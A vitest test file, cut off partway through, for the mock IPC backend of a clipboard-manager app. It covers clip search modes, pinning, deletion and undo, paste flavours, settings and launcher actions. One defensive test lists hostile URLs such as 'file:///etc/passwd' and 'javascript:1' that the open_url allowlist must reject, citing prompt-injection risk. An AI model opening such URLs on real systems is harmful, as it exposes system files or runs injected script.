import { beforeEach, describe, expect, it, vi } from 'vitest';
import {
  __resetMock,
  __setAccessibilityGranted,
  __setClipFlavors,
  __setClipMeta,
  __setLayoutWithoutV,
  __setOsVersion,
  __setPasteTargetChanged,
  mockCalls,
  mockInvoke,
  mockPastes,
  redactClipIn,
  sentAHiddenClip,
  threadsCitingClip,
} from './mock';
import { emitMock, onDibsEvent } from './events';
import { MOCK_HOME } from './mockFiles';
import { CLIP_LINK } from '../surfaces/ask/links';
import type { Answer, Clip, DeletedItems, LatchedTarget, NoteSummary, UndoOutcome } from '@dibs/api';

/** A row of `list_actions` / `list_apps`, as much of it as these tests read. */
interface Row {
  id: string;
  title: string;
  kind: string;
  source: string;
  appliesToKinds: string[];
}

beforeEach(() => {
  __resetMock();
});

describe('mock IPC backend', () => {
  it('answers the demo script as Rust does: currency and weather offer live answers until they are on', async () => {
    // Live answers ship off, so the harness's weather row was a lie — a forecast, as if they
    // were on (the re-check, 2026-10-27). It offers them, like the currency row, until the
    // setting is on, and then answers with the numbers Rust gave on 2026-10-27.
    for (const query of ['100 USD to AED', 'weather in new york']) {
      const offer = await mockInvoke<Answer>('answer_query', { query });
      expect(offer.needsLive, query).toBe(true);
      expect(offer.subtitle).toContain('Frankfurter');
      expect(offer.subtitle).toContain('Open-Meteo');
    }
    await mockInvoke('set_setting', { key: 'answers.live', value: true });
    expect((await mockInvoke<Answer>('answer_query', { query: '100 USD to AED' })).text).toBe('367.25 AED');
    const forecast = await mockInvoke<Answer>('answer_query', { query: 'weather in new york' });
    expect(forecast.text).toBe('51°F Clear');
    expect(forecast.query).toBe('weather in new york');
    expect((await mockInvoke<Answer>('answer_query', { query: '100 divided by 12' })).text).toBe('8.333333333');
  });

  it('returns fixture clips for an empty query', async () => {
    const clips = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 50 });
    expect(clips.length).toBe(50);
    expect(clips[0]).toHaveProperty('previewText');
    expect(clips[0]).toHaveProperty('kind');
  });

  it('filters clips by substring, case-insensitively, in exact mode', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const target = all.find((c) => c.previewText.length > 8)!;
    const needle = target.previewText.slice(2, 8);

    const hits = await mockInvoke<Clip[]>('list_clips', {
      query: needle.toUpperCase(),
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 1000,
    });

    expect(hits.length).toBeGreaterThan(0);
    expect(hits.every((c) => c.previewText.toLowerCase().includes(needle.toLowerCase()))).toBe(true);
  });

  /**
   * The harness honours the mode the *request* names, and refuses one it does not know.
   *
   * Both halves mirror Rust. `list_clips` takes `mode` as a required argument precisely so a
   * request describes itself, and a harness that defaulted it — or that read
   * `clipboard.searchMode` out of the settings map, which is what the real command used to do —
   * would let a caller look correct here and be answered in a different mode by the binary.
   * A double must not accept what production refuses (AGENTS.md §1.5).
   */
  it('honours the mode the request names and refuses one it does not know', async () => {
    // `\d` is a character class as a pattern and three literal characters as a substring, so
    // the same query has to come back with different lists — which is the only way to show
    // that the *request's* mode decided, rather than a default or the settings map.
    const query = '\\d';
    const regex = await mockInvoke<Clip[]>('list_clips', { query, mode: 'regex', sort: 'firstCopiedAt', limit: 1000 });
    const exact = await mockInvoke<Clip[]>('list_clips', { query, mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });

    expect(regex.length).toBeGreaterThan(0);
    expect(regex.length).toBeGreaterThan(exact.length);

    await expect(
      mockInvoke<Clip[]>('list_clips', { query: 'anything', mode: 'fuzy', sort: 'firstCopiedAt', limit: 10 }),
    ).rejects.toThrow(/fuzy.*exact, fuzzy, regex, mixed/);
    await expect(mockInvoke<Clip[]>('list_clips', { query: '', limit: 10 })).rejects.toThrow(
      /`mode` is required/,
    );
  });

  it('sorts pinned clips first', async () => {
    const clips = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const firstUnpinned = clips.findIndex((c) => !c.pinned);
    const lastPinned = clips.map((c) => c.pinned).lastIndexOf(true);
    expect(lastPinned).toBeLessThan(firstUnpinned);
  });

  it('covers every ClipKind, so no renderer branch goes untested', async () => {
    const clips = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const kinds = new Set(clips.map((c) => c.kind));
    for (const k of ['text', 'url', 'json', 'code', 'color', 'image', 'file', 'email', 'git-sha']) {
      expect(kinds).toContain(k);
    }
  });

  it('returns the settings defaults', async () => {
    const s = await mockInvoke<Record<string, unknown>>('get_settings', {});
    // Unlimited since the history was measured holding a million clips — the
    // schema's default, which this mock reads from the generated fixture.
    expect(s['clipboard.historySize']).toBe(0);
    expect(s['clipboard.searchMode']).toBe('fuzzy');
  });

  it('throws loudly, naming the command, for an unknown command', async () => {
    await expect(mockInvoke('not_a_real_command')).rejects.toThrow(/not_a_real_command/);
    await expect(mockInvoke('not_a_real_command')).rejects.toThrow(/src\/ipc\/mock\.ts/);
  });

  it('adds an honest delay so loading states are exercised', async () => {
    const start = Date.now();
    await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1 });
    expect(Date.now() - start).toBeGreaterThanOrEqual(5);
  });
});

describe('mock IPC mutation ergonomics', () => {
  it('toggle_pin flips a clip pinned state and re-sorts', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const unpinned = all.find((c) => !c.pinned)!;

    const toggled = await mockInvoke<Clip>('toggle_pin', { id: unpinned.id });
    expect(toggled.pinned).toBe(true);

    const after = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    expect(after.find((c) => c.id === unpinned.id)?.pinned).toBe(true);
  });

  it('delete_clip removes the clip from subsequent list_clips results', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const victim = all[0]!;

    await mockInvoke('delete_clip', { id: victim.id });

    const after = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    expect(after.find((c) => c.id === victim.id)).toBeUndefined();
    expect(after.length).toBe(all.length - 1);
  });

  it('undo_delete puts the last deleted clip back, and never a hidden one', async () => {
    // The harness has to hold DIBS-M55's bargain the way `store::trash` does, or `dev:web`
    // shows an Undo the product refuses (a hidden clip) or loses one it promises.
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const victim = all.find((c) => !c.pinned)!;

    const outcome = await mockInvoke('delete_clip', { clipId: victim.id });
    expect(outcome).toEqual({ removed: 1, recoverable: 1, keepDays: 7 });
    const back = await mockInvoke<UndoOutcome>('undo_delete', {});
    expect(back.restored.map((c) => c.id)).toEqual([victim.id]);
    expect(back.stillHeld).toBe(0);
    const after = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    expect(after.length).toBe(all.length);

    await mockInvoke('set_clip_secret', { clipId: victim.id, secret: true });
    await expect(mockInvoke('delete_clip', { clipId: victim.id })).rejects.toThrow(
      'hidden clip deletion requires confirmation',
    );
    expect(
      await mockInvoke('delete_clip', { clipId: victim.id, hiddenConfirmed: true }),
    ).toMatchObject({ recoverable: 0 });
    expect(await mockInvoke<UndoOutcome>('undo_delete', {})).toEqual({
      restored: [],
      restoredCount: 0,
      stillHeld: 0,
      keepDays: 7,
      evicted: 0,
      earlierDeleteAt: null,
    });
  });

  it('counts the window, erases it on request, and erases everything when told to', async () => {
    // `dev:web` has to show the Settings row and the Clear sheet's erase doing what Rust does:
    // a window that empties, and a history that is gone with no ⌘Z left to bring it back.
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const [a, b] = all.filter((c) => !c.pinned);
    await mockInvoke('delete_clip', { clipId: a!.id });
    await mockInvoke('delete_clip', { clipId: b!.id });
    expect(await mockInvoke<DeletedItems>('deleted_items', {})).toMatchObject({ count: 2 });

    expect(await mockInvoke<DeletedItems>('erase_deleted_items', {})).toMatchObject({ count: 2 });
    expect(await mockInvoke<DeletedItems>('deleted_items', {})).toMatchObject({ count: 0 });
    expect((await mockInvoke<UndoOutcome>('undo_delete', {})).restored).toEqual([]);

    expect(await mockInvoke<number>('erase_history', {})).toBe(all.length - 2);
    const after = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    expect(after).toEqual([]);
  });

  it('paste_clip resolves for a real id and throws for an unknown one', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1 });
    await expect(mockInvoke('paste_clip', { id: all[0]!.id })).resolves.toBeUndefined();
    await expect(mockInvoke('paste_clip', { id: 'does-not-exist' })).rejects.toThrow(/does-not-exist/);
  });
});

/**
 * `paste_clip` declares `id` and `plain: Option<bool>`
 * (`src-tauri/src/ipc/commands.rs:341-345`) and this arm took `id` alone, so the
 * harness could not tell a plain paste from a styled one. Every assertion below is
 * about what the *double did*; `mockCalls('paste_clip')` already answered what the
 * renderer sent, and a suite that only has the second is asserting against itself.
 */
describe('paste_clip writes the shape the command declares', () => {
  async function firstClipId(): Promise<string> {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1 });
    return all[0]!.id;
  }

  /**
   * Three states, not two. `Option<bool>` is `Some(true)`, `Some(false)` and `None`
   * on the wire, and `DIBS-095` criterion 4 asserts that `keepOpen` is **absent**
   * rather than `false` when the setting decided — so a double that folded absent
   * into `false` would make that criterion unprovable at the only tier every
   * parallel session can run.
   */
  it('keeps plain: true, plain: false and an absent plain as three different answers', async () => {
    const id = await firstClipId();

    await mockInvoke('paste_clip', { id, plain: true });
    expect(mockPastes()[0]!.plain).toBe(true);

    await mockInvoke('paste_clip', { id, plain: false });
    expect(mockPastes()[1]!.plain).toBe(false);

    await mockInvoke('paste_clip', { id });
    expect(mockPastes()[2]!.plain).toBeUndefined();
    // The assertion that matters: absent is not `false`. `toBeUndefined` alone would
    // pass against a double that returned `undefined` for everything.
    expect(mockPastes()[2]!.plain).not.toBe(false);
    expect(mockPastes()).toHaveLength(3);
  });

  /** serde refuses a fourth inhabitant before the command body runs, so this does too. */
  it('refuses a plain that is not a boolean', async () => {
    const id = await firstClipId();
    await expect(mockInvoke('paste_clip', { id, plain: 'yes' })).rejects.toThrow(/must be a boolean/);
    expect(mockPastes()).toHaveLength(0);
  });

  /**
   * The `web` tier's version of `commands.rs:382-392`.
   *
   * The multi-flavour clip comes from `__setClipFlavors` because **not one of the 999
   * fixtures has two flavours** — `scripts/generate-fixtures.mjs:220` gives every clip
   * exactly one `public.utf8-plain-text`, and `DIBS-094` `## Fixtures required` records
   * the question as open (*"not verified as present"*). It is verified absent now:
   * `rg -o '"uti": *"[^"]*"' src/fixtures/clips.json | sort | uniq -c` answers
   * `999 "uti": "public.utf8-plain-text"` and nothing else.
   */
  it('writes only the plain-text flavour for a plain paste, and all of them otherwise', async () => {
    const id = await firstClipId();
    __setClipFlavors(id, [
      { uti: 'public.html', byteSize: 64 as unknown as bigint, inline: true },
      { uti: 'public.utf8-plain-text', byteSize: 12 as unknown as bigint, inline: true },
    ]);

    await mockInvoke('paste_clip', { id, plain: true });
    expect(mockPastes()[0]!.flavors).toHaveLength(1);
    expect(mockPastes()[0]!.flavors[0]!.uti).toBe('public.utf8-plain-text');

    // The control: without `plain` the styled flavour survives. Without this half the
    // assertion above would pass against a double that wrote plain text always.
    await mockInvoke('paste_clip', { id });
    expect(mockPastes()[1]!.flavors.map((flavor) => flavor.uti)).toEqual([
      'public.html',
      'public.utf8-plain-text',
    ]);
  });

  /**
   * `commands.rs:394-396`: a plain paste of a clip with no plain-text flavour is an
   * `Err`, not an empty write. A double that wrote nothing and returned success would
   * make "paste this HTML as plain text" a green test over a binary that refuses it.
   */
  it('refuses a plain paste of a clip with no plain-text flavour', async () => {
    const id = await firstClipId();
    __setClipFlavors(id, [{ uti: 'public.html', byteSize: 64 as unknown as bigint, inline: true }]);
    await expect(mockInvoke('paste_clip', { id, plain: true })).rejects.toThrow(
      /no plain-text representation/,
    );
    expect(mockPastes()).toHaveLength(0);

    // Not plain, and the same clip pastes: the refusal is about the filter, not the clip.
    await expect(mockInvoke('paste_clip', { id })).resolves.toBeUndefined();
    expect(mockPastes()).toHaveLength(1);
  });

  /**
   * `keepOpen` is the spelling **on the wire**. Rust declares `keep_open` and Tauri
   * camelCases it, which is the `clip_id`/`clipId` trap the dispatch switch documents:
   * a renderer sending the snake_case spelling has its keep-open dropped by serde and
   * its panel closed against the built binary while passing here.
   */
  it('reads keepOpen and refuses the snake_case spelling serde would drop', async () => {
    const id = await firstClipId();

    await mockInvoke('paste_clip', { id, plain: true, keepOpen: true });
    expect(mockPastes()[0]!.keepOpen).toBe(true);

    await expect(mockInvoke('paste_clip', { id, keep_open: true })).rejects.toThrow(/keepOpen/);
    expect(mockPastes()).toHaveLength(1);
  });

  /**
   * And it is recorded rather than obeyed, which is the whole point of this task.
   *
   * The argument is not on the wire yet — `DIBS-095` criterion 8 says *"exactly 3 after
   * this lands … and 2 today"* — so the binary drops it and hides the panel whatever
   * the caller sent. The setting decides here because the setting decides there
   * (`commands.rs:414-420`). When `keep_open` lands, this test is the one that has to
   * change, deliberately.
   */
  it('lets behavior.keepOpenAfterPaste decide the hide, not the argument', async () => {
    const id = await firstClipId();

    await mockInvoke('paste_clip', { id, keepOpen: true });
    expect(mockPastes()[0]!.surfaceHidden).toBe(true);

    await mockInvoke('set_setting', { key: 'behavior.keepOpenAfterPaste', value: true });
    await mockInvoke('paste_clip', { id });
    expect(mockPastes()[1]!.surfaceHidden).toBe(false);
  });

  it('forgets its pastes on reset', async () => {
    await mockInvoke('paste_clip', { id: await firstClipId() });
    expect(mockPastes()).toHaveLength(1);
    __resetMock();
    expect(mockPastes()).toHaveLength(0);
  });
});

describe('hostile-content fixtures', () => {
  it('includes a clip whose previewText is 8000+ characters, unsliced', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const huge = all.find((c) => c.previewText.length >= 8000);
    expect(huge).toBeDefined();
  });

  it('includes multi-line clips', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const multiline = all.filter((c) => c.previewText.includes('\n'));
    expect(multiline.length).toBeGreaterThan(0);
  });

  it('includes clips that differ only in whitespace', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const normalize = (t: string) => t.replace(/\s+/g, ' ').trim();
    const groups = new Map<string, Clip[]>();
    for (const c of all) {
      const key = normalize(c.previewText);
      groups.set(key, [...(groups.get(key) ?? []), c]);
    }
    // Some fixed-choice generators (e.g. 'rtf', 'html') legitimately repeat an
    // identical string many times across the random tail — that is an exact
    // duplicate, not a whitespace-only difference. Only a group whose members
    // are *not* all byte-identical demonstrates the latter.
    const whitespaceOnlyGroup = [...groups.values()].find(
      (g) => g.length > 1 && new Set(g.map((c) => c.previewText)).size > 1,
    );
    expect(whitespaceOnlyGroup).toBeDefined();
    expect(new Set(whitespaceOnlyGroup!.map((c) => c.previewText)).size).toBeGreaterThan(1);
  });

  it('includes right-to-left script text', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const rtl = all.find((c) => /[֐-ۿ]/.test(c.previewText));
    expect(rtl).toBeDefined();
  });

  it('includes emoji', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const emoji = all.find((c) => /\p{Extended_Pictographic}/u.test(c.previewText));
    expect(emoji).toBeDefined();
  });

  it('includes a very long unbroken token with no whitespace', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const longToken = all.find((c) => c.previewText.split(/\s+/).some((tok) => tok.length > 200));
    expect(longToken).toBeDefined();
  });

  it('includes CJK text', async () => {
    const all = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const cjk = all.find((c) => /[一-鿿぀-ヿ가-힣]/.test(c.previewText));
    expect(cjk).toBeDefined();
  });
});

describe('the search mirrors what Rust indexes', () => {
  /**
   * A clip findable only by the name the user gave it has to be findable here.
   *
   * The first of the three divergences decision D4 names, and the one with teeth:
   * `store::search::indexed_body` puts the **name first**, because for a named
   * credential the name is very often the only string the user could type — the
   * content is a random token. This file matched `previewText` alone, and
   * `src/surfaces/clipboard/testing.ts` did match the label, so naming a clip worked
   * in vitest and not in the harness every UI stream develops against.
   */
  it('finds a clip by the name it was given, not only by its text', async () => {
    const [target] = await mockInvoke<Clip[]>('list_clips', {
      query: 'Root cause: a race',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 10,
    });
    expect(target).toBeDefined();

    await mockInvoke('set_clip_label', { clipId: target!.id, label: 'Zephyr credential' });

    // A phrase that appears nowhere in 999 fixture clips, so a hit can only be the name.
    const byName = await mockInvoke<Clip[]>('list_clips', {
      query: 'zephyr credential',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 50,
    });
    expect(byName.map((c) => c.id)).toContain(target!.id);
  });

  /**
   * And a hidden clip is findable by its name and by *nothing else*.
   *
   * `clips::may_index_contents` keeps a secret out of the index entirely (§1.4), so a
   * double that went on matching the contents it had just hidden would let a test prove
   * a leak was acceptable. This is the one place where mirroring Rust makes the harness
   * strictly *less* permissive, which is the safe direction.
   */
  it('stops matching a clip contents once it is marked secret', async () => {
    const [target] = await mockInvoke<Clip[]>('list_clips', {
      query: 'Root cause: a race',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 10,
    });
    await mockInvoke('set_clip_label', { clipId: target!.id, label: 'Zephyr credential' });
    await mockInvoke('set_clip_secret', { clipId: target!.id, secret: true });

    const byContents = await mockInvoke<Clip[]>('list_clips', {
      query: 'Root cause: a race',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 50,
    });
    expect(byContents.map((c) => c.id)).not.toContain(target!.id);

    const byName = await mockInvoke<Clip[]>('list_clips', {
      query: 'zephyr',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 50,
    });
    expect(byName.map((c) => c.id)).toContain(target!.id);
  });

  /**
   * Whitespace in a `fuzzy` query is dropped, and only in `fuzzy`.
   *
   * The second divergence. `Matcher::subsequence` filters whitespace out and
   * `Matcher::substring` does not, so `ret fn` finds `retry function` in Rust — the
   * example `SearchMode::Fuzzy`'s own doc comment gives — and matched nothing in either
   * double. Asserted as a *relationship* between two queries rather than against a
   * fixture count, so it cannot be satisfied by a number that happens to agree.
   */
  it('ignores whitespace in a fuzzy query and honours it in an exact one', async () => {
    const spaced = await mockInvoke<Clip[]>('list_clips', { query: 'ret fn', mode: 'fuzzy', sort: 'firstCopiedAt', limit: 1000 });
    const tight = await mockInvoke<Clip[]>('list_clips', { query: 'retfn', mode: 'fuzzy', sort: 'firstCopiedAt', limit: 1000 });

    expect(spaced.length).toBeGreaterThan(0);
    expect(spaced.map((c) => c.id)).toEqual(tight.map((c) => c.id));

    // `exact` keeps it, so the same query is a literal three-plus-space-plus-two
    // substring and finds strictly less.
    const exact = await mockInvoke<Clip[]>('list_clips', { query: 'ret fn', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    expect(exact.length).toBeLessThan(spaced.length);
  });

  /** A trailing space must not change a pattern, because Rust compiles the trimmed query. */
  it('compiles a regex from the trimmed query, as store::search does', async () => {
    const tidy = await mockInvoke<Clip[]>('list_clips', { query: 'utm_', mode: 'regex', sort: 'firstCopiedAt', limit: 1000 });
    const padded = await mockInvoke<Clip[]>('list_clips', { query: '  utm_  ', mode: 'regex', sort: 'firstCopiedAt', limit: 1000 });
    expect(tidy.length).toBeGreaterThan(0);
    expect(padded.map((c) => c.id)).toEqual(tidy.map((c) => c.id));
  });
});

describe('the mock records what was sent', () => {
  /**
   * The recorder exists so a scenario can assert *what was sent*, not only what came
   * back — and it records before the artificial delay on purpose. A test that read the
   * recorder after awaiting could not tell "never fired" from "fired and is in flight",
   * which is exactly how a criterion once passed vacuously by reading `fake.calls`
   * before a 60 ms debounce had run.
   */
  it('records a call before the round trip resolves, with its arguments', async () => {
    const pending = mockInvoke('copy_text', { text: 'ninety-nine' });
    expect(mockCalls('copy_text')).toEqual([{ cmd: 'copy_text', args: { text: 'ninety-nine' } }]);
    await pending;
    expect(mockCalls('copy_text')).toHaveLength(1);
  });

  /** A refused call still happened, so it is still recorded. */
  it('records a call that rejects', async () => {
    await expect(mockInvoke('open_url', { url: 'file:///etc/passwd' })).rejects.toThrow();
    expect(mockCalls('open_url')).toHaveLength(1);
    expect(mockCalls()).toHaveLength(1);
  });

  it('forgets everything on reset, so one stream cannot see another stream calls', async () => {
    await mockInvoke('quit_app');
    expect(mockCalls()).toHaveLength(1);
    __resetMock();
    expect(mockCalls()).toHaveLength(0);
  });
});

describe('settings come from the generated schema', () => {
  /**
   * `get_settings` answers every key, because `Settings::effective()` does.
   *
   * These twelve used to be hand-written literals here — a second source of truth,
   * which §1.7 exists to forbid — and the cost was not a wrong value but a missing one:
   * `ai.defaultProvider` and `ai.defaultModel` were absent, so `ask_send` in a browser
   * tab could not resolve a provider at all.
   */
  it('answers with every key in the schema, at its declared default', async () => {
    const schema = await mockInvoke<{ key: string; default: unknown }[]>('get_settings_schema');
    const effective = await mockInvoke<Record<string, unknown>>('get_settings');

    expect(schema.length).toBeGreaterThan(40);
    for (const def of schema) {
      expect(effective).toHaveProperty(def.key);
      expect(effective[def.key]).toEqual(def.default);
    }
  });
});

describe('the ⌘K catalogue and the Launcher', () => {
  /**
   * No arguments is the catalogue: the registry, and deliberately no applications.
   *
   * Several hundred bundles would be a six-figure payload on every panel open, and
   * would hand their ordering to a client that cannot see `applies_to`.
   */
  it('answers a bare list_actions with the registry and no applications', async () => {
    const rows = await mockInvoke<Row[]>('list_actions', {});
    expect(rows.length).toBeGreaterThan(40);
    expect(rows.every((row) => row.source === 'registry')).toBe(true);
    // The machine verbs are in there, which is what `launcherIpc::commandsOnly` filters
    // for — and the reason the fixture is generated from the real registry rather than
    // hand-written: the roster `src/surfaces/actions/devBackend.ts` used to carry had no
    // `source` at all, so that filter found nothing in a browser tab.
    expect(rows.some((row) => row.id.startsWith('system.'))).toBe(true);
    expect(rows.some((row) => row.id.startsWith('window.'))).toBe(true);
  });

  it('adds applications only once something is typed', async () => {
    const bare = await mockInvoke<Row[]>('list_actions', { filter: '' });
    expect(bare.some((row) => row.source === 'discovered')).toBe(false);

    const typed = await mockInvoke<Row[]>('list_actions', { filter: 'saf' });
    expect(typed.filter((row) => row.source === 'discovered').map((row) => row.title)).toContain(
      'Safari',
    );
  });

  /**
   * `ranking::MAX_DISCOVERED_ROWS` is 12, and it is a refusal rather than a budget: no
   * built-in verb may be pushed out of the palette by the launcher. A harness with no
   * cap would show thirty applications in a browser and twelve in the app.
   */
  it('caps discovered rows at twelve, however many match', async () => {
    // A single letter every application in the fixture contains somewhere.
    const rows = await mockInvoke<Row[]>('list_actions', { filter: 'a' });
    const discovered = rows.filter((row) => row.source === 'discovered');
    expect(discovered.length).toBeLessThanOrEqual(12);
  });

  /**
   * A clip verb is offered only for the kinds it declares, and never for none of them.
   *
   * `appliesToKinds` is the serialised stand-in for `applies_to` (spec §5.2): an empty
   * list means "makes no claim", which must read as "might apply". Reading it the other
   * way would empty the panel for every verb that works on any text, which is most of
   * them.
   */
  it('offers a clip verb only for a kind it declares', async () => {
    const [json] = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 }).then(
      (clips) => clips.filter((c) => c.kind === 'json'),
    );
    const [image] = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 }).then(
      (clips) => clips.filter((c) => c.kind === 'image'),
    );
    expect(json).toBeDefined();
    expect(image).toBeDefined();

    const forJson = await mockInvoke<Row[]>('list_actions', { clipId: json!.id, filter: 'json' });
    const forImage = await mockInvoke<Row[]>('list_actions', { clipId: image!.id, filter: 'json' });

    const jsonOnly = (rows: Row[]) =>
      rows.some((row) => row.appliesToKinds.length > 0 && row.appliesToKinds.includes('json'));
    expect(jsonOnly(forJson)).toBe(true);
    expect(jsonOnly(forImage)).toBe(false);
  });

  it('lists every application for an empty filter, which is what ⌘3 opens with', async () => {
    const rows = await mockInvoke<Row[]>('list_apps', {});
    expect(rows.length).toBeGreaterThan(5);
    expect(rows.every((row) => row.source === 'discovered')).toBe(true);
    // Frecency-ordered, which for the fixture means the order it declares — so the
    // harness cannot make an order look right that the app will not produce.
    expect(rows[0]!.title).toBe('Safari');
  });

  /**
   * `run_action` refuses everything Rust refuses.
   *
   * Three refusals, and each one is a way a panel could otherwise offer a verb the app
   * rejects: an id nothing knows, a verb whose noun the context does not carry, and a
   * clip verb that does not apply to this clip's kind.
   */
  it('refuses an unknown verb, a missing noun, and a kind mismatch', async () => {
    await expect(mockInvoke('run_action', { id: 'nope.nope', query: '' })).rejects.toThrow(
      /no action with id 'nope.nope'/,
    );

    // `case.upper` is a clip verb, and there is no clip here.
    await expect(mockInvoke('run_action', { id: 'case.upper', clipId: null, query: '' })).rejects.toThrow(
      /needs a selected clip/,
    );

    const images = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    const image = images.find((c) => c.kind === 'image')!;
    await expect(
      mockInvoke('run_action', { id: 'json.pretty', clipId: image.id, query: '' }),
    ).rejects.toThrow(/does not apply to a 'image' clip/);
  });

  /**
   * `get_app_icon` answers a picture, says `null` when it cannot, and refuses a stranger.
   *
   * All three halves matter and each is a different claim about the double:
   *
   * - **A picture at all**, because the alternative — `null` for everything, which is what
   *   `get_clip_image` honestly has to do — would make the launcher's icons unexercisable
   *   in `dev:web`, and that is the capability gap decision D4 exists to close.
   * - **A PNG specifically**, because Rust produces nothing else. An SVG here would let a
   *   consumer that only handles PNG pass in a browser tab and fail in the app.
   * - **`null` for at least one application**, because `None` is an ordinary answer in
   *   Rust: a `.app` need not carry an icon AppKit will rasterise. A harness that always
   *   produced one would leave the row's fallback as a branch that only runs in the app.
   * - **A refusal for an unknown id**, because `AppCatalog::noun` is the boundary that
   *   keeps `app.trash` pointed at applications, and a double that answered for any string
   *   would let a caller look correct against a binary that rejects it.
   */
  it('answers an application icon, admits when it has none, and refuses a stranger', async () => {
    const icon = await mockInvoke<string | null>('get_app_icon', { id: 'app.safari' });
    expect(icon).toMatch(/^data:image\/png;base64,/);

    const rows = await mockInvoke<Row[]>('list_apps', {});
    const without = await Promise.all(
      rows.map(async (row) => [row.id, await mockInvoke('get_app_icon', { id: row.id })] as const),
    );
    expect(
      without.filter(([, answer]) => answer === null).length,
      'no fixture application answers null, so the row fallback never runs in dev:web',
    ).toBeGreaterThan(0);

    await expect(mockInvoke('get_app_icon', { id: 'app.not-installed' })).rejects.toThrow(
      /no application with id 'app.not-installed'/,
    );
    // A verb is not an application either: `noun` resolves discovered rows only.
    await expect(mockInvoke('get_app_icon', { id: 'system.restart' })).rejects.toThrow(
      /no application with id/,
    );

    // …and that last assertion passes for the *wrong reason*, which is worth pinning rather
    // than leaving as luck. `system.restart` is refused because it is absent from the
    // application catalogue, not because it is a registry row — so the arm's `source` clause
    // is unreachable while every fixture row is `discovered`. This is the premise that keeps
    // the two doubles' boundaries equivalent in practice; the moment a registry row is added
    // to `src/fixtures/apps.json` it stops holding, and this is the assertion that says so
    // instead of the divergence appearing silently.
    expect(
      rows.filter((row) => (row as { source?: string }).source !== 'discovered'),
      'a non-discovered row reached the app catalogue: get_app_icon must now be checked ' +
        'against it directly, because its `source` guard is no longer dead code',
    ).toEqual([]);
  });

  it('answers a launch with close, because the user has been sent somewhere else', async () => {
    const result = await mockInvoke<{ type: string }>('run_action', {
      id: 'app.safari',
      clipId: null,
      query: '',
    });
    expect(result.type).toBe('close');
  });
});

describe('the boundaries a browser tab must still respect', () => {
  /**
   * `open_url`'s scheme allowlist is the security control, not a formality: the command
   * is reachable from model output rendered in a webview, so a prompt injection handing
   * `file:///…` to Launch Services is the threat it exists for. A double that opened
   * anything would let a test prove the guard was unnecessary.
   */
  it('opens only http, https and mailto links', async () => {
    await expect(mockInvoke('open_url', { url: 'https://example.com' })).resolves.toBeUndefined();
    await expect(mockInvoke('open_url', { url: 'mailto:a@b.co' })).resolves.toBeUndefined();
    for (const url of ['file:///etc/passwd', 'x-apple.systempreferences:whatever', 'javascript:1']) {
      await expect(mockInvoke('open_url', { url })).rejects.toThrow(/only http, https and mailto/);
    }
  });

  /** `PrivacyPane` is an enum and not a URL, so a fourth pane is a rejected command. */
  it('opens only the three System Settings panes Dibs can explain', async () => {
    await expect(mockInvoke('open_privacy_pane', { pane: 'accessibility' })).resolves.toBeUndefined();
    await expect(mockInvoke('open_privacy_pane', { pane: 'fileVault' })).rejects.toThrow(
      /'fileVault' is not a pane/,
    );
  });

  /** Both key commands validate the provider id, because both of Rust's do. */
  it('refuses a provider id Dibs does not know, on set and on delete', async () => {
    // Premise: Ask AI is on. With it off Rust still names a bad provider id first — it is
    // checked before the switch — but refuses before it ever looks at the key's shape.
